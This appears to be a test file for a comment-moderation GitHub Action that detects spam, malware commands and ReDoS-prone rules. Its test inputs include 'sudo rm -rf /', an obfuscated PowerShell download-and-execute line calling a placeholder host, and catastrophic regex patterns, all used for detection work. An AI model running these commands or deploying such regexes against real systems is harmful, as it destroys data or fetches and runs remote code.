  assert.strictEqual(outputs.severity, 'low');
  assert.strictEqual(outputs.flagged, '1');
  const deleteCall = calls.find((c) => c.options.method === 'DELETE');
  assert.ok(deleteCall);

  const overridden = await runAction({
    env: {
      GITHUB_WORKSPACE: workspace,
      INPUT_ACTION: 'flag',
      INPUT_SEVERITY: 'high'
    },
    event: commentEvent('mediumtrigger')
  });
  assert.strictEqual(overridden.outputs.action, 'flag');
  assert.strictEqual(overridden.outputs.severity, 'high');
  assert.strictEqual(overridden.outputs.flagged, '0');
});

test('delete mode removes an issue comment with the supplied token', async () => {
  const { calls, outputs } = await runAction({ env: { INPUT_ACTION: 'delete', INPUT_TOKEN: 'test-token' }, event: commentEvent('Buy followers today') });
  const deleteCall = calls.find((c) => c.options.method === 'DELETE');
  assert.ok(deleteCall);
  assert.strictEqual(deleteCall.url, 'https://api.github.com/repos/octo/repo/issues/comments/123');
  assert.strictEqual(deleteCall.options.headers.Authorization, 'Bearer test-token');
  assert.strictEqual(outputs.moderated, '1');
});

test('delete mode uses the review-comment route for pull request review comments', async () => {
  const { calls } = await runAction({ env: { INPUT_ACTION: 'delete', INPUT_TOKEN: 't', GITHUB_EVENT_NAME: 'pull_request_review_comment' }, event: commentEvent('Buy followers today') });
  const deleteCall = calls.find((c) => c.options.method === 'DELETE');
  assert.ok(deleteCall);
  assert.strictEqual(deleteCall.url, 'https://api.github.com/repos/octo/repo/pulls/comments/123');
});

test('comment mode posts a moderation comment with marker', async () => {
  const fetchImpl = async (url) => {
    if (String(url).includes('/issues/1/comments?')) return { ok: true, status: 200, statusText: 'OK', text: async () => '[]' };
    return { ok: true, status: 201, statusText: 'Created', text: async () => '{"id":999}' };
  };
  const { calls, outputs } = await runAction({ env: { INPUT_ACTION: 'comment', INPUT_TOKEN: 't' }, event: { action: 'created', issue: { number: 1 }, comment: { id: 55, body: 'Buy followers today', user: { login: 'spammer' }, author_association: 'NONE', html_url: 'https://github.com/octo/repo/issues/1#issuecomment-55', issue_url: 'https://api.github.com/repos/octo/repo/issues/1' } }, fetchImpl });
  assert.strictEqual(outputs.flagged, '1');
  assert.strictEqual(outputs.moderated, '1');
  const post = calls.find((c) => c.options.method === 'POST' && String(c.options.body || '').includes('comment-guard-ref: 55'));
  assert.ok(post);
});

test('ambiguous comment POST is verified by marker without a duplicate retry', async () => {
  let comments = [];
  let postCount = 0;
  const fetchImpl = async (url, options = {}) => {
    const route = String(url);
    if (route.endsWith('/user')) return { ok: true, status: 200, statusText: 'OK', text: async () => '{"login":"guard[bot]"}' };
    if (route.includes('/issues/1/comments?')) return { ok: true, status: 200, statusText: 'OK', text: async () => JSON.stringify(comments) };
    if (options.method === 'POST') {
      postCount += 1;
      const data = JSON.parse(options.body);
      comments.push({ id: 999, body: data.body, user: { login: 'guard[bot]', type: 'Bot' } });
      return { ok: false, status: 500, statusText: 'Internal Server Error', text: async () => 'upstream error' };
    }
    throw new Error(`Unexpected request ${options.method || 'GET'} ${route}`);
  };
  const { outputs } = await runAction({
    env: { INPUT_ACTION: 'comment', INPUT_TOKEN: 't' },
    event: { action: 'created', issue: { number: 1 }, comment: { id: 56, body: 'Buy followers today', user: { login: 'spammer' }, author_association: 'NONE', issue_url: 'https://api.github.com/repos/octo/repo/issues/1' } },
    fetchImpl
  });
  assert.strictEqual(outputs.moderated, '1');
  assert.strictEqual(postCount, 1);
});

test('actual delete permission failure is surfaced without an earlier write', async () => {
  const { calls, outputs } = await runAction({
    env: { INPUT_ACTION: 'delete', INPUT_TOKEN: 't' },
    event: commentEvent('Buy followers today'),
    fetchImpl: async (url, options) => {
      if (String(url).endsWith('/issues/comments/123') && options.method === 'DELETE') {
        return { ok: false, status: 403, statusText: 'Forbidden', text: async () => 'permission denied' };
      }
      return { ok: true, status: 204, statusText: 'No Content', text: async () => '' };
    }
  });
  assert.strictEqual(outputs.flagged, '1');
  assert.strictEqual(outputs.moderated, '0');
  const deleteCall = calls.find((c) => c.options.method === 'DELETE');
  assert.ok(deleteCall, 'delete attempted directly');
  assert.strictEqual(deleteCall.url, 'https://api.github.com/repos/octo/repo/issues/comments/123');
  assert.strictEqual(calls.filter((call) => call.options.method === 'POST').length, 0);
});

test('scan timeouts default to review and skip all moderation actions', async () => {
  const logs = [];
  const { calls, outputs } = await runAction({
    env: { INPUT_ACTION: 'delete', INPUT_TOKEN: 't' },
    event: commentEvent('slow content'),
    scanCommentImpl: async () => ({
      timedOut: true,
      hits: [{ rule: 'scan-timeout', severity: 'high' }],
      level: 'low', score: 0,
      assessment: 'Scan timed out and could not be evaluated.'
    }),
    log: (line) => logs.push(line)
  });
  assert.strictEqual(outputs.flagged, '1');
  assert.strictEqual(outputs.moderated, '0');
  assert.strictEqual(outputs.level, 'low');
  assert.strictEqual(calls.filter((call) => ['POST', 'DELETE'].includes(call.options.method)).length, 0);
  assert.ok(logs.some((line) => line.includes('flagged for manual review')));
});

test('scan-timeout-action=delete deletes timed-out comments even when the normal action is flag', async () => {
  const { calls, outputs } = await runAction({
    env: { INPUT_ACTION: 'flag', INPUT_TOKEN: 't', 'INPUT_SCAN-TIMEOUT-ACTION': 'delete' },
    event: commentEvent('slow content'),
    scanCommentImpl: async () => ({
      timedOut: true,
      hits: [{ rule: 'scan-timeout', severity: 'high' }],
      level: 'high', score: 999,
      assessment: 'Scan timed out and could not be evaluated.'
    }),
    fetchImpl: async (url, options) => options.method === 'DELETE'
      ? { ok: true, status: 204, statusText: 'No Content', text: async () => '' }
      : { ok: true, status: 200, statusText: 'OK', text: async () => '{"login":"bot"}' }
  });
  assert.strictEqual(outputs.flagged, '1');
  assert.strictEqual(outputs.moderated, '1');
  assert.ok(calls.some((call) => call.options.method === 'DELETE' && call.url.endsWith('/issues/comments/123')));
});

test('scan-timeout-action=delete respects dry-run and requires a token', async () => {
  const timeoutScanner = async () => ({ timedOut: true, hits: [{ rule: 'scan-timeout', severity: 'high' }], level: 'high', score: 999 });
  const dryRun = await runAction({
    env: { INPUT_ACTION: 'flag', 'INPUT_SCAN-TIMEOUT-ACTION': 'delete', INPUT_DRY_RUN: 'true' },
    event: commentEvent('slow content'),
    scanCommentImpl: timeoutScanner
  });
  assert.strictEqual(dryRun.outputs.flagged, '1');
  assert.strictEqual(dryRun.outputs.moderated, '0');
  await assert.rejects(runAction({
    env: { INPUT_ACTION: 'flag', 'INPUT_SCAN-TIMEOUT-ACTION': 'delete' },
    event: commentEvent('slow content'),
    scanCommentImpl: timeoutScanner
  }), /Set the token input/);
  await assert.rejects(runAction({
    env: { 'INPUT_SCAN-TIMEOUT-ACTION': 'comment' },
    event: commentEvent('x')
  }), /Unknown scan-timeout-action/);
});

test('dry-run prevents mutating actions', async () => {
  const { calls, outputs } = await runAction({ env: { INPUT_ACTION: 'delete', INPUT_TOKEN: 't', INPUT_DRY_RUN: 'true' }, event: commentEvent('Buy followers today') });
  const mutating = calls.filter((c) => c.options.method === 'DELETE' || c.options.method === 'POST');
  assert.strictEqual(mutating.length, 0);
  assert.strictEqual(outputs.flagged, '1');
  assert.strictEqual(outputs.moderated, '0');
});

test('trusted commenters are skipped by default but can be scanned with none', async () => {
  for (const association of ['OWNER', 'MEMBER', 'COLLABORATOR']) {
    const { calls, outputs } = await runAction({ env: { INPUT_ACTION: 'delete', INPUT_TOKEN: 't' }, event: commentEvent('Buy followers today', { author_association: association }) });
    const mutating = calls.filter((c) => c.options.method === 'DELETE' || c.options.method === 'POST');
    assert.strictEqual(mutating.length, 0, association);
    assert.strictEqual(outputs.scanned, '0', association);
  }
  const scanned = await runAction({ env: { INPUT_ACTION: 'delete', INPUT_TOKEN: 't', 'INPUT_TRUSTED-ASSOCIATIONS': 'none' }, event: commentEvent('Buy followers today', { author_association: 'OWNER' }) });
  const deleteCalls = scanned.calls.filter((c) => c.options.method === 'DELETE');
  assert.strictEqual(deleteCalls.length, 1);
});

test('deleted-comment events are ignored and unsupported events rejected', async () => {
  const ignored = await runAction({ event: commentEvent('Buy followers today', {}, 'deleted') });
  assert.strictEqual(ignored.outputs.scanned, '0');
  await assert.rejects(runAction({ env: { GITHUB_EVENT_NAME: 'push' }, event: commentEvent('x') }), /supports/);
});

test('a comment already gone is not an error', async () => {
  const { outputs } = await runAction({ env: { INPUT_ACTION: 'delete', INPUT_TOKEN: 't' }, event: commentEvent('Buy followers today'), fetchImpl: async () => ({ ok: false, status: 404, statusText: 'Not Found', text: async () => '' }) });
  assert.strictEqual(outputs.flagged, '1');
  assert.strictEqual(outputs.moderated, '0');
});

test('invalid action/severity/timeout are rejected', async () => {
  await assert.rejects(runAction({ env: { INPUT_ACTION: 'purge' }, event: commentEvent('x') }), /Unknown action/);
  await assert.rejects(runAction({ env: { INPUT_SEVERITY: 'urgent' }, event: commentEvent('x') }), /Unknown severity/);
  await assert.rejects(runAction({ env: { 'INPUT_CONTEXT-SCORING': 'sometimes' }, event: commentEvent('x') }), /context-scoring must be true or false/);
  await assert.rejects(runAction({ env: { 'INPUT_SCAN-TIMEOUT-MS': 'soon' }, event: commentEvent('x') }), /scan-timeout-ms/);
  await assert.rejects(runAction({ env: { 'INPUT_SCAN-TIMEOUT-ACTION': 'comment' }, event: commentEvent('x') }), /Unknown scan-timeout-action/);
});

// The catastrophic pattern is built directly (bypassing the compile-time ReDoS gate)
// so this test exercises the worker timeout backstop, which is the second line of
// defense for patterns that slip past the static heuristic.
const SLOW_COMMENT = 'a'.repeat(45) + '!';

test('scan timeout input is validated', () => {
  assert.strictEqual(parseScanTimeout(''), 2000);
  assert.strictEqual(parseScanTimeout(' 500 '), 500);
  for (const bad of ['abc', '-5', '50', '99999', '1.5', '1e3']) assert.throws(() => parseScanTimeout(bad), /scan-timeout-ms/, bad);
});

test('the threaded scan gives the same answer as the direct scan', async () => {
  const rules = compileRules(parseCustomRules(JSON.stringify([{ id: 'blocked-word', severity: 'high', patterns: ['badword'] }])));
  for (const text of ['This contains BADWORD.', 'Buy followers today', 'Thanks, this fixed my build!', '']) {
    const threaded = await analyzeCommentWithTimeout(text, rules, 5000);
    const direct = analyzeComment(text, rules);
    assert.strictEqual(threaded.level, direct.level, text);
    assert.strictEqual(threaded.hits.length, direct.hits.length, text);
    const threadedRuleOnly = await analyzeCommentWithTimeout(text, rules, 5000, 20, 150, false);
    const directRuleOnly = analyzeComment(text, rules, 20, 150, false);
    assert.strictEqual(threadedRuleOnly.level, directRuleOnly.level, `context disabled: ${text}`);
    assert.strictEqual(threadedRuleOnly.score, directRuleOnly.score, `context disabled: ${text}`);
  }
  const weightedRules = parseCustomRules(JSON.stringify([
    { id: 'weighted-thread-rule', severity: 'high', scoreWeight: 1, patterns: ['weightedmarker'] }
  ]));
  const weightedThreaded = await analyzeCommentWithTimeout('weightedmarker', weightedRules, 5000);
  const weightedDirect = analyzeComment('weightedmarker', weightedRules);
  assert.strictEqual(weightedThreaded.score, weightedDirect.score);
  assert.strictEqual(weightedThreaded.score, 1);
});

test('a scan that runs too long is stopped and reported as indeterminate', async () => {
  const slowRule = { id: 'slow-rule', description: 'slow-rule', severity: 'low', patterns: [new RegExp('(a+)+$', 'gi')] };
  const start = Date.now();
  const result = await analyzeCommentWithTimeout(SLOW_COMMENT, [slowRule], 300);
  assert.strictEqual(result.timedOut, true);
  assert.strictEqual(result.level, 'low');
  assert.strictEqual(result.hits[0].rule, 'scan-timeout');
  assert.match(result.hits[0].description, /could not be evaluated/);
  assert.doesNotMatch(result.hits[0].description, /hostile/);
  assert.ok(Date.now() - start < 3000);
});

test('custom rules reject catastrophic (ReDoS) patterns before compilation', () => {
  assert.throws(
    () => parseCustomRules(JSON.stringify([{ id: 'risky', severity: 'low', patterns: ['(a+)+$'] }])),
    /ReDoS risk/
  );
  assert.throws(
    () => parseCustomRules(JSON.stringify([{ id: 'risky', severity: 'low', patterns: ['(\\d+)+'] }])),
    /ReDoS risk/
  );
});

test('isReDoSRisk flags the classic catastrophic shapes but accepts the bundled-safe ones', () => {
  for (const risky of ['(a+)+', '(a+)+$', '(\\d+)+', '(\\w+)+', '(.*)*', '(x|xx)+', '(a|a)+', '([a-z]+)*', '(\\s*)*', '(a+){2,}', '(a*)*']) {
    assert.strictEqual(isReDoSRisky(risky), true, `expected risky: ${risky}`);
    assert.ok(detectReDoSRisk(risky), `expected a reason: ${risky}`);
  }
  for (const safe of ['phishing', 'credential\\s*(stealer|harvester|stuffing)', '(.)\\1{20,}', '\\b(haha|lol|xd)\\b(\\s+\\b(haha|lol|xd)\\b){5,}', '("[^"\'\\n]{1,6}"\\s*\\+\\s*){2,8}', 'buy\\s+(now|cheap)', 'a{2,3}', '\\b[A-Z]{25,}\\b']) {
    assert.strictEqual(isReDoSRisky(safe), false, `expected safe: ${safe}`);
  }
});

test('lenient rule sources skip ReDoS-risky patterns with a warning instead of throwing', () => {
  const warnings = [];
  const log = (line) => warnings.push(line);
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'cg-redos-'));
  fs.mkdirSync(path.join(dir, '.github'), { recursive: true });
  fs.writeFileSync(path.join(dir, '.github', 'comment-guard.json'), JSON.stringify({
    rules: [
      { id: 'safe-rule', severity: 'medium', patterns: ['legitword'] },
      { id: 'risky-rule', severity: 'medium', patterns: ['(a+)+'] }
    ]
  }));
  const config = loadRepoConfig(dir, log);
  assert.strictEqual(config.rules.length, 1);
  assert.strictEqual(config.rules[0].id, 'safe-rule');
  assert.ok(warnings.some((w) => w.includes('repo-config') && w.includes('ReDoS risk')));
});

test('violent-extremism rules detect bomb-making terms', () => {
  const rules = compileRules([]);
  const result = analyzeComment('TNT and C4 are explosive materials', rules);
  assert.ok(result.hits.some((h) => h.rule === 'bomb-making'));
  assert.strictEqual(result.hits[0].severity, 'high');
});

test('shouldFlag works with low severity threshold', () => {
  const rules = compileRules([]);
  const result = analyzeComment('sudo rm -rf /', rules);
  assert.strictEqual(shouldFlag(result, 'low'), true);
  assert.strictEqual(shouldFlag(result, 'medium'), true);
  assert.strictEqual(shouldFlag(result, 'high'), true);
});

test('normalizeText handles chained concatenation', () => {
  assert.strictEqual(normalizeText("'a'+'b'+'c'"), "'abc'");
  assert.strictEqual(normalizeText("'i'+'ex'"), "'iex'");
});

test('normalizeText handles format operator with multiple args', () => {
  assert.strictEqual(normalizeText('"{1}{0}" -f "ex","i"'), '"iex"');
  assert.strictEqual(normalizeText('"s{0}scan.s{1}" -f "fc","bs"'), '"sfcscan.sbs"');
});

test('spam-and-abuse rules detect obvious promotion', () => {
  const rules = compileRules([]);
  const result = analyzeComment('Buy followers today cheap', rules);
  assert.ok(result.hits.some((h) => h.rule === 'obvious-promotion-spam'));
});

test('spam-and-abuse rules detect obvious promotion', () => {
  const rules = compileRules([]);
  const result = analyzeComment('Buy followers today cheap', rules);
  assert.ok(result.hits.some((h) => h.rule === 'obvious-promotion-spam'));
});

test('suspicious-link rule detects shortened links', () => {
  const rules = compileRules([]);
  const result = analyzeComment('Check out https://bit.ly/xyz and https://tinyurl.com/abc', rules);
  assert.ok(result.hits.some((h) => h.rule === 'high-fp-link-shorteners'));
});

test('evasion-detected rule interacts correctly with severity thresholds', () => {
  const rules = compileRules([]);
  const split = analyzeComment("& ('i'+'ex') (irm 'http://example.invalid/a')", rules);
  assert.strictEqual(split.level, 'high');
  assert.ok(split.hits.some((hit) => hit.rule === 'evasion-detected'));
  assert.strictEqual(shouldFlag(split, 'medium'), true);
  assert.strictEqual(shouldFlag(split, 'high'), true);
});

test('all bundled rule IDs are loaded correctly', () => {
  const rules = compileRules([]);
  const ruleIds = rules.map((r) => r.id);
  const expectedIds = [
    'obvious-promotion-spam','link-spam','suspicious-link','prompt-injection',
    'gibberish-flood','all-caps-shouting',
    'remote-access-trojan','malicious-command','malware-distribution',
    'suspicious-windows-commands','download-and-execute','obfuscated-execution',
    'string-building-near-execution','string-obfuscation-primitives',
    'bomb-making','high-fp-security-terms','high-fp-link-shorteners',
    'high-fp-hate-terms','high-fp-self-harm-terms','high-fp-violent-extremism-terms'
  ];
  for (const id of expectedIds) {
    assert.ok(ruleIds.includes(id), `missing bundled rule ${id}`);
  }
});
